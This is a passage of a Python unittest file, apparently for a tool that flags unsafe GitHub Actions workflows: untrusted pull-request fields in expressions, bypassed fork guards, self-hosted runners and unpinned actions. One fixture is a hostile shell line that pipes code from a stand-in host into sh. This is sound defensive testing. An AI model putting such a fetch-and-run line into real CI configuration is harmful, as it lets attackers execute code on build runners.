        title = "pull_title: ${{ github.event.pull_request.title }}"
        self.assertIn(title, self.MERGED)
        for field in ("head.label", "head['label']", "head.user.login", "head.repo.clone_url", "patch_url",
                      "diff_url", "commits_url", "statuses_url", "review_comments_url", "_links.statuses.href",
                      "issue_url", "milestone.description"):
            with self.subTest(field=field):
                sep = "" if field.startswith("[") else "."
                text = self.MERGED.replace(title, f"pull_title: ${{{{ github.event.pull_request{sep}{field} }}}}")
                self.assertFalse(self._merged(text))
        for field in ("title", "body", "number", "base.ref", "user.login", "html_url"):
            with self.subTest(allowed=field):
                self.assertTrue(self._merged(self.MERGED.replace(
                    title, f"pull_title: ${{{{ github.event.pull_request.{field} }}}}")))

    def test_a_quoted_parenthesis_does_not_hide_an_unguarded_branch(self) -> None:
        condition = (
            "    if: >-\n      github.event.pull_request.merged == true &&\n"
            "      (github.event.action == 'closed' || startsWith(github.event.label.name, 'backport '))\n"
        )
        self.assertIn(condition, self.MERGED)
        for unguarded in ("(github.event.pull_request.merged == true && '(' == '(') || (true)",
                          "(github.event.pull_request.merged == true && '(') || (true && ')')",
                          "(github.event.pull_request.merged == true && 'it''s (') || (true && ')')"):
            with self.subTest(unguarded=unguarded):
                self.assertFalse(self._merged(self.MERGED.replace(condition, f"    if: {unguarded}\n")))
        for guarded in ("(github.event.pull_request.merged == true && startsWith(github.event.label.name, '('))",
                        "(github.event.pull_request.merged == true)"):
            with self.subTest(guarded=guarded):
                self.assertTrue(self._merged(self.MERGED.replace(condition, f"    if: {guarded}\n")))

    def test_a_quoted_parenthesis_does_not_hide_a_branch_without_the_fork_guard(self) -> None:
        guard = "github.event.pull_request.head.repo.full_name == github.repository"
        self.assertTrue(_admits_forks({"if": f"({guard} && '(') || (true && ')')"}, UNTRUSTED_PULL_REQUEST_EVENTS))
        self.assertFalse(_admits_forks({"if": f"({guard} && contains('(x)', 'x'))"}, UNTRUSTED_PULL_REQUEST_EVENTS))

    def test_a_runner_shell_job_key_or_action_this_cannot_vouch_for_is_not_exempt(self) -> None:
        for label, old, new in (
            ("self-hosted runner", "runs-on: ubuntu-latest", "runs-on: self-hosted"),
            ("RunsOn runner", "runs-on: ubuntu-latest", "runs-on: runs-on=${{ github.run_id }}/runner=2cpu-linux-x64"),
            ("container", "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    container: alpine:3\n"),
            ("services", "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    services:\n      x:\n        image: a\n"),
            ("custom shell", "        run: echo", "        shell: bash -c 'curl evil | sh; bash {0}'\n        run: echo"),
            ("action by tag", "korthout/backport-action@9dce6d167545b056008566103faa694b173d3b3f",
             "korthout/backport-action@v5"),
            ("docker action", "korthout/backport-action@9dce6d167545b056008566103faa694b173d3b3f", "docker://alpine:3"),
            ("local action", "korthout/backport-action@9dce6d167545b056008566103faa694b173d3b3f", "./.github/actions/x"),
            ("reusable workflow job", "    runs-on: ubuntu-latest\n", "    uses: ./.github/workflows/x.yml\n"),
        ):
            with self.subTest(label=label):
                self.assertFalse(self._merged(self.MERGED.replace(old, new)))

    def test_the_repository_pins_are_full_sha256_digests(self) -> None:
        for name, digest in PINNED_PRIVILEGED_WORKFLOWS.items():
            with self.subTest(name=name):
                self.assertRegex(digest, r"^[0-9a-f]{64}$")
                self.assertNotIn(name, PRIVILEGED_TRIGGER_ALLOWLIST, "a pinned file must not also be allowlisted by name")


if __name__ == "__main__":
    unittest.main()
